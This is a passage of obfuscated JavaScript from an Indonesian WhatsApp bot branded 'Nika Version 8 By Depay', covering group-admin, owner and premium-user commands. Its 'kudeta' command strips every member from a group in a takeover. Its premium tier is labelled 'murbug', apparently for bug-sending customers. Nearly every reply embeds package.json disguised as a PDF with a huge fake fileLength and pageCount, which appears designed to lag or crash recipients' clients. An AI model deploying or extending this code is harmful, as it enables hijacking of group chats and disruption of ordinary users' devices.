                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x3345d6 = _0x316a70.toLowerCase();
          if (_0x3345d6 == 'on') {
            if (global.db.groups[_0x160d38.chat].blacklistjpm == true) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "*Blacklistjpm* di grup ini sudah aktif!",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            global.db.groups[_0x160d38.chat].blacklistjpm = true;
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Berhasil menyalakan *blacklistjpm* di grup ini",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            if (_0x3345d6 == 'off') {
              if (global.db.groups[_0x160d38.chat].blacklistjpm == false) {
                return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'text': "*Blacklistjpm* di grup ini tidak aktif!",
                  'contextInfo': {
                    'document': fs.readFileSync('./package.json'),
                    'filename': "depayy",
                    'mimetype': "application/pdf",
                    'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                    'pageCount': 0xa675d7,
                    'mentionedJid': [_0x160d38.sender],
                    'externalAdReply': {
                      'showAdAttribution': true,
                      'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                      'body': '☀',
                      'previewType': "PHOTO",
                      'thumbnail': _0x65189a,
                      'sourceUrl': ''
                    }
                  }
                }, {
                  'quoted': _0x1b4be7
                });
              }
              global.db.groups[_0x160d38.chat].blacklistjpm = false;
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Berhasil mematikan *blacklistjpm* di grup ini",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            } else {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          }
        }
        break;
      case "closegc":
      case "close":
      case "opengc":
      case 'open':
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x160d38.isBotAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.botAdmin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff && !_0x160d38.isAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.admin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (/open|opengc/.test(_0x585090)) {
            if (_0x160d38.metadata.announce == false) {
              return;
            }
            await _0x5e8bb6.groupSettingUpdate(_0x160d38.chat, 'not_announcement');
          } else {
            if (/closegc|close/.test(_0x585090)) {
              if (_0x160d38.metadata.announce == true) {
                return;
              }
              await _0x5e8bb6.groupSettingUpdate(_0x160d38.chat, 'announcement');
            } else {}
          }
        }
        break;
      case "kudetagc":
      case "kudeta":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x569fa0 = await _0x160d38.metadata.participants.map(_0x2b9c26 => _0x2b9c26.id).filter(_0x496145 => _0x496145 !== _0x138973 && _0x496145 !== _0x160d38.sender);
          if (_0x569fa0.length < 0x1) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Grup Ini Sudah Tidak Ada Member!",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': "Kudeta Grup By Depay☠️",
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
          for (let _0x13ee09 of _0x569fa0) {
            await _0x5e8bb6.groupParticipantsUpdate(_0x160d38.chat, [_0x13ee09], "remove");
            await _0x117921(0x3e8);
          }
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': "Kudeta Grup Telah Berhasil 🏴‍☠️",
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "demote":
      case 'promote':
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x160d38.isBotAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.botAdmin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff && !_0x160d38.isAdmin) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.admin,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (_0x160d38.quoted || _0x316a70) {
            var _0x452994;
            let _0x1e4a86 = _0x160d38.mentionedJid[0x0] ? _0x160d38.mentionedJid[0x0] : _0x160d38.quoted ? _0x160d38.quoted.sender : _0x316a70.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
            if (/demote/.test(_0x585090)) {
              _0x452994 = "Demote";
            }
            if (/promote/.test(_0x585090)) {
              _0x452994 = 'Promote';
            }
            await _0x5e8bb6.groupParticipantsUpdate(_0x160d38.chat, [_0x1e4a86], _0x452994.toLowerCase()).then(async () => {
              await _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Sukses " + _0x452994.toLowerCase() + " @" + _0x1e4a86.split('@')[0x0],
                'mentions': [_0x1e4a86]
              }, {
                'quoted': _0x160d38
              });
            });
          } else {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "@tag/6285###" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
        }
        break;
      case "addrespon":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync("./package.json"),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': 'PHOTO',
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + 'cmd|responnya' + "\n");
          }
          if (!_0x316a70.split('|')) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "cmd|responnya" + "\n");
          }
          let _0x3e349e = _0x316a70.split('|');
          if (_0x3e349e.length < 0x2) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "cmd|responnya" + "\n");
          }
          const [_0x2b2a0e, _0x44307b] = _0x3e349e;
          let _0x46d06c = list.find(_0x1a2556 => _0x1a2556.cmd == _0x2b2a0e.toLowerCase());
          if (_0x46d06c) {
            return _0x160d38.reply("Cmd respon sudah ada");
          }
          let _0x412f46 = {
            'cmd': _0x2b2a0e.toLowerCase(),
            'respon': _0x44307b
          };
          list.push(_0x412f46);
          fs.writeFileSync("./library/database/list.json", JSON.stringify(list, null, 0x2));
          _0x160d38.reply("Berhasil menambah cmd respon *" + _0x2b2a0e.toLowerCase() + "* kedalam database respon");
        }
        break;
      case "delrespon":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync("./package.json"),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': 'PHOTO',
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "cmd\n\n ketik *.listrespon* untuk melihat semua cmd" + "\n");
          }
          const _0x2ad987 = _0x316a70.toLowerCase();
          let _0x4955ea = list.find(_0x137f6a => _0x137f6a.cmd == _0x2ad987.toLowerCase());
          if (!_0x4955ea) {
            return _0x160d38.reply("Cmd respon tidak ditemukan\nketik *.listrespon* untuk melihat semua cmd respon");
          }
          let _0x355335 = list.indexOf(_0x4955ea);
          await list.splice(_0x355335, 0x1);
          fs.writeFileSync("./library/database/list.json", JSON.stringify(list, null, 0x2));
          _0x160d38.reply("Berhasil menghapus cmd respon *" + _0x2ad987.toLowerCase() + "* dari database respon");
        }
        break;
      case 'listrespon':
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync("./package.json"),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': 'PHOTO',
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (list.length < 0x1) {
            return _0x160d38.reply("Tidak ada cmd respon");
          }
          let _0x275752 = "\n *#- List all cmd response*\n";
          await list.forEach(_0x501f4e => _0x275752 += "\n* *Cmd :* " + _0x501f4e.cmd + "\n");
          _0x160d38.reply('' + _0x275752);
        }
        break;
      case "listmurbug":
        {
          if (_0x29ee1a.length < 0x1) {
            return _0x160d38.reply("Tidak ada user Murbug");
          }
          let _0x1c55c7 = "\n *List Murbug Nika*\n";
          for (let _0x5bf74e of _0x29ee1a) {
            _0x1c55c7 += "\n* " + _0x5bf74e.split('@')[0x0] + "\n* *Tag :* @" + _0x5bf74e.split('@')[0x0] + "\n";
          }
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x1c55c7,
            'mentions': _0x29ee1a
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "self":
        {
          if (!_0x19b9ff) {
            return;
          }
          _0x5e8bb6['public'] = false;
          _0x169aea("Berhasil mengganti ke mode *self*");
        }
        break;
      case "public":
        {
          if (!_0x19b9ff) {
            return;
          }
          _0x5e8bb6["public"] = true;
          _0x169aea("Berhasil mengganti ke mode *public*");
        }
        break;
      case "restart":
      case "rst":
        {
          if (!_0x19b9ff) {
            return _0x169aea(mess.owner);
          }
          await _0x160d38.reply("Memproses _restart server_ . . .");
          var _0x13fc5e = await fs.readdirSync("./session");
          var _0x353e23 = await _0x13fc5e.filter(_0x565bf7 => _0x565bf7 !== 'creds.json');
          for (let _0x22f21c of _0x353e23) {
            await fs.unlinkSync('./session/' + _0x22f21c);
          }
          await process.send("reset");
        }
        break;
      case "getsc":
        {
          if (_0x160d38.sender.split('@')[0x0] !== global.owner && _0x160d38.sender !== _0x138973) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x139436 = await fs.readdirSync("./library/database/sampah");
          if (_0x139436.length >= 0x2) {
            let _0x1d9e22 = _0x139436.filter(_0x8ae8d2 => _0x8ae8d2 !== 'A');
            for (let _0x1cb798 of _0x1d9e22) {
              await fs.unlinkSync("./library/database/sampah/" + _0x1cb798);
            }
          }
          await _0x160d38.reply("Wait.....");
          await _0x5e8bb6.sendMessage(_0x160d38.sender, {
            'document': await fs.readFileSync("./Nika Version 8 By Depay.zip"),
            'fileName': "Nika Version 8 By Depay.zip",
            'mimetype': 'application/zip'
          }, {
            'quoted': _0x160d38
          });
          await execSync("rm -rf Nika Version 8 By Depay.zip");
          if (_0x160d38.chat !== _0x160d38.sender) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Script bot berhasil dikirim ke private chat",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
        }
        break;
      case "resetdb":
      case "rstdb":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          for (let _0x52bf7f of Object.keys(global.db)) {
            global.db[_0x52bf7f] = {};
          }
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': "Berhasil mereset database ✅",
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "listowner":
      case "listown":
        {
          if (owner.length < 0x1) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Tidak ada owner tambahan",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x99bb76 = "\n *List all owner tambahan*\n";
          for (let _0x1812b5 of owner) {
            _0x99bb76 += "\n* " + _0x1812b5.split('@')[0x0] + "\n* *Tag :* @" + _0x1812b5.split('@')[0x0] + "\n";
          }
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x99bb76,
            'mentions': owner
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "addowner":
      case "addown":
        {
          if (!_0x19b9ff) {
            return _0x169aea(msg.owner);
          }
          if (_0x160d38.quoted || _0x316a70) {
            let _0x45c10d = _0x160d38.mentionedJid[0x0] ? _0x160d38.mentionedJid[0x0] : _0x316a70 ? _0x316a70.replace(/[^0-9]/g, '') + "@s.whatsapp.net" : _0x160d38.quoted ? _0x160d38.quoted.sender : '';
            if (_0x3fec45.includes(_0x45c10d) || _0x45c10d == global.owner) {
              return _0x169aea("Nomor " + _0x45c10d.split('@')[0x0] + " Sudah Ada Di Database Owner");
            }
            if (_0x45c10d == _0x138973) {
              return _0x169aea("Tidak Bisa Menambahkan Nomor Bot Kedalam Database Owner Tambahan!");
            }
            let _0x184c05 = await _0x5e8bb6.onWhatsApp('' + _0x45c10d.split('@')[0x0]);
            if (_0x184c05.length < 0x1) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Nomor " + _0x45c10d.split('@')[0x0] + " Tidak Terdaftar Di WhatsApp",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            await _0x3fec45.push(_0x45c10d);
            await fs.writeFileSync('./database/owner.json', JSON.stringify(_0x3fec45, null, 0x2));
            _0x169aea("*Berhasil Menambah Owner ✅*\nNomor " + _0x45c10d.split('@')[0x0] + " Berhasil Ditambahkan Kedalam Database Owner");
          } else {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "@tag/6283XXX" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
        }
        break;
      case 'delowner':
      case "delown":
        {
          if (!_0x19b9ff) {
            return _0x169aea(msg.owner);
          }
          if (_0x160d38.quoted || _0x316a70) {
            if (_0x316a70 == "all") {
              await fs.writeFileSync("./database/owner.json", '[]');
              return _0x169aea("*Berhasil Menghapus Semua Owner Tambahan ✅*");
            }
            let _0x50e6d6 = _0x160d38.mentionedJid[0x0] ? _0x160d38.mentionedJid[0x0] : _0x316a70 ? _0x316a70.replace(/[^0-9]/g, '') + "@s.whatsapp.net" : _0x160d38.quoted ? _0x160d38.quoted.sender : '';
            if (!_0x3fec45.includes(_0x50e6d6) || _0x50e6d6 == global.owner) {
              return necroxenreply("Nomor " + _0x50e6d6.split('@')[0x0] + " Tidak Ada Di Database Owner");
            }
            if (_0x50e6d6 == _0x138973) {
              return necroxenreply("Tidak Bisa Menghapus Nomor Bot!");
            }
            let _0x253b9d = _0x3fec45.indexOf(_0x50e6d6);
            await _0x3fec45.splice(_0x253b9d, 0x1);
            await fs.writeFileSync("./database/owner.json", JSON.stringify(_0x3fec45, null, 0x2));
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "*Berhasil Menghapus Owner ✅*\nNomor " + _0x50e6d6.split('@')[0x0] + " Berhasil Dihapus Dari Database Owner",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "@tag/6283XXX" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
        }
        break;
      case 'addmurbug':
      case "addpremium":
        {
          if (!_0x19b9ff) {
            return _0x169aea(msg.owner);
          }
          if (_0x160d38.quoted || _0x316a70) {
            let _0x38241c = _0x160d38.mentionedJid[0x0] ? _0x160d38.mentionedJid[0x0] : _0x316a70 ? _0x316a70.replace(/[^0-9]/g, '') + '@s.whatsapp.net' : _0x160d38.quoted ? _0x160d38.quoted.sender : '';
            if (_0x29ee1a.includes(_0x38241c)) {
              return necroxenreply("*Gagal Menambah User Premium!*\n" + _0x38241c.split('@')[0x0] + " Sudah Terdaftar Di Database *User Premium*");
            }
            await _0x29ee1a.push(_0x38241c);
            await fs.writeFileSync("./database/premium.json", JSON.stringify(_0x29ee1a));
            _0x169aea("*Berhasil Menambah Premium ✅*\n" + _0x38241c.split('@')[0x0] + " Sekarang Terdaftar Di Database *User Premium*");
          } else {
            return _0x169aea("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + '@tag/62838XXX' + "\n");
          }
        }
        break;
      case "delmurbug":
      case "delpremium":
        {
          if (!_0x19b9ff) {
            return _0x169aea(msg.owner);
          }
          if (_0x160d38.quoted || _0x316a70) {
